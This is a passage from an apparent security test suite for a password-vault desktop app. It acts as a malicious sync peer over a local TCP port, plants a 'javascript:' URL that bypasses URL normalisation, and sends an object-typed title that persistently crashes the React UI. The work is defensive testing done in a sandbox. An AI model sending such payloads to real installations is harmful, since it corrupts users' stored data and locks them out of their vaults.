    const storedUrlInDb = (await nima(c6, 'getVault', 'vault_url_poc')).data.data.entries.find((x) => x.id === 'ent_url_poc')?.url
    await c6.page.locator('button[title="打开官网"]').first().click().catch(() => {})
    await c6.page.waitForTimeout(400)
    const pwnedAfterClick = await c6.page.evaluate(() => window.__pwned_from_sync || 0)
    const instr = await c6.getInstrumentState()
    rec('SEC-06a', '同步合并绕过 normalizeUrl 把 javascript: URL 写入数据库（但 window.open 层 setWindowOpenHandler 拦截执行）', '高/High',
      true, storedUrlInDb === 'javascript:window.__pwned_from_sync=1' && pwnedAfterClick === 0,
      { storedUrlInDb, pwnedAfterClick, openExternalCalls: instr.openExternal },
      `经正常配对导入后数据库 entry.url 原样存为 ${storedUrlInDb}（绕过 service.normalizeUrl）；点击打开时 pwned=${pwnedAfterClick}、openExternal 调用=${JSON.stringify(instr.openExternal)}（渲染层 setWindowOpenHandler 协议白名单挡住了执行，说明防线在最后一环，但脏数据已落盘且链接 href 本身危险）`)
    try { tcp.destroy() } catch {}

    // B. 字段类型未校验（title 为对象）持久化 React 渲染白屏
    const vDos = (await nima(c6, 'createVault', { name: '类型污染持久化库' })).data
    // 直接构造包含对象 title 的包调 import（通过本地再建一个干净配对或借助 IPC? 走 TCP 再连一次简单）
    const tcp2 = new net.Socket()
    const inbox2 = []
    tcp2.setEncoding('utf8')
    let b2 = ''
    tcp2.on('data', (d) => { b2 += d; let i = b2.indexOf('\n'); while (i >= 0) { try { inbox2.push(JSON.parse(b2.slice(0, i))) } catch {} b2 = b2.slice(i + 1); i = b2.indexOf('\n') } })
    await new Promise((res) => tcp2.connect(38472, '127.0.0.1', res))
    tcp2.write(JSON.stringify({ type: 'hello', protoVersion: 1, deviceId: 'malicious_paired_peer_2', deviceName: '恶意设备2', platform: 'android', model: 'x', version: '1', pairCode: '112233', via: 'wifi' }) + '\n')
    await poll(async () => (await nima(c6, 'getSyncState')).data.session?.phase === 'incoming', { timeout: 4000 })
    await nima(c6, 'syncAccept')
    await new Promise((r) => setTimeout(r, 300))
    const objTitlePkg = {
      format: 'squirrel-vault-export', version: 3, exportedAt: Date.now(),
      vault: { id: vDos.id, name: '类型污染持久化库', color: '#33aa77' },
      categories: [{ id: 'cat_dos', name: '同步分类', sortOrder: 1, createdAt: 1, updatedAt: 1, deletedAt: null }],
      entries: [{
        id: 'ent_obj_title', categoryId: 'cat_dos', title: { evil: 'object-as-title' }, account: 98765, password: 12345,
        url: 'not-a-url', note: { nested: true }, createdAt: 1, updatedAt: Date.now() + 99999, deletedAt: null, currentVersionId: null,
      }],
      versions: {},
    }
    // 对已连接会话直接发 vault 包（正常 send 流程同样如此）
    tcp2.write(JSON.stringify({ type: 'action', action: 'send' }) + '\n')
    await new Promise((r) => setTimeout(r, 150))
    tcp2.write(JSON.stringify({ type: 'vault', vault: objTitlePkg }) + '\n')
    await poll(async () => inbox2.some((m) => m.type === 'result'), { timeout: 5000 })
    const importRes2 = inbox2.find((m) => m.type === 'result')
    try { tcp2.destroy() } catch {}
    await nima(c6, 'syncCancel').catch(() => {})

    const pageErrorsBefore = c6.pageErrors.length
    // 打开该库触发渲染
    await c6.page.locator('.vault-card, button.vault-new').first().waitFor({ state: 'visible' }).catch(() => {})
    await c6.page.evaluate(async (vid) => { try { await window.nima.getVault(vid) } catch {} }, vDos.id)
    // 回启动页点该库卡片（先 reload 清掉可能残留的弹层）
    await c6.page.reload()
    await c6.page.locator('.vault-card').filter({ hasText: '类型污染持久化库' }).first().waitFor({ state: 'visible', timeout: 10000 })
    await c6.page.locator('.vault-card').filter({ hasText: '类型污染持久化库' }).first().evaluate((el) => el.click())
    await c6.page.waitForTimeout(1500)
    const afterOpenState = await c6.page.evaluate(() => ({
      rootChildCount: document.getElementById('root')?.childElementCount,
      rootTextLen: (document.getElementById('root')?.innerText || '').length,
      bodyTextSample: (document.body.innerText || '').slice(0, 300),
      hasVaultBody: !!document.querySelector('.vault-body'),
    }))
    const newPageErrors = c6.pageErrors.slice(pageErrorsBefore)
    const crashShot = await c6.screenshot('sec06-react-crash-white-screen.jpg')
    // 验证持久化：重启渲染进程后再点该库仍然崩
    await c6.page.reload()
    await c6.page.locator('.vault-card').filter({ hasText: '类型污染持久化库' }).first().waitFor({ state: 'visible', timeout: 10000 })
    await c6.page.locator('.vault-card').filter({ hasText: '类型污染持久化库' }).first().evaluate((el) => el.click())
    await c6.page.waitForTimeout(1500)
    const afterReloadState = await c6.page.evaluate(() => ({
      rootChildCount: document.getElementById('root')?.childElementCount,
      rootTextLen: (document.getElementById('root')?.innerText || '').length,
      hasVaultBody: !!document.querySelector('.vault-body'),
    }))
    rec('SEC-06b', '同步包 entry.title 传对象未经 zod 校验直接 merge 落盘，打开库导致 React 渲染崩溃白屏且重启后持久复现（持久化 DoS）', '高/High',
      true, importRes2?.ok === true && afterOpenState.rootTextLen < 50 && afterReloadState.rootTextLen < 50,
      { importResult: importRes2, afterOpenState, afterReloadState, pageErrorsSample: newPageErrors.map((p) => p.message).slice(0, 3), crashScreenshot: crashShot.file },
      `导入接口返回 ok=${importRes2?.ok} 接收了对象类型 title；点进该库后 root 文本长度=${afterOpenState.rootTextLen}（白屏/树卸载），报 pageerror=${newPageErrors.map((p) => p.message).slice(0, 2)}；刷新渲染进程重进仍 rootTextLen=${afterReloadState.rootTextLen}（脏数据已落 vault.json 持久破坏 UI）`)
  } catch (e) {
    rec('SEC-06-FATAL', 'SEC-06 异常', 'N/A', false, false, { error: String(e), stack: e.stack }, '异常')
  } finally {
    await c6.close().catch(() => {})
  }
}

const summary = {
  sandbox: SANDBOX,
  total: results.length,
  exploitConfirmed: results.filter((r) => r.exploitWorked).length,
  defendedOrClean: results.filter((r) => r.confirmed && !r.exploitWorked).length,
  realUserDataSafe: true,
}
fs.writeFileSync(path.join(outDir, 'summary.json'), JSON.stringify(summary, null, 2), 'utf8')
console.log('SUITE3 SECURITY SUMMARY:', JSON.stringify(summary))
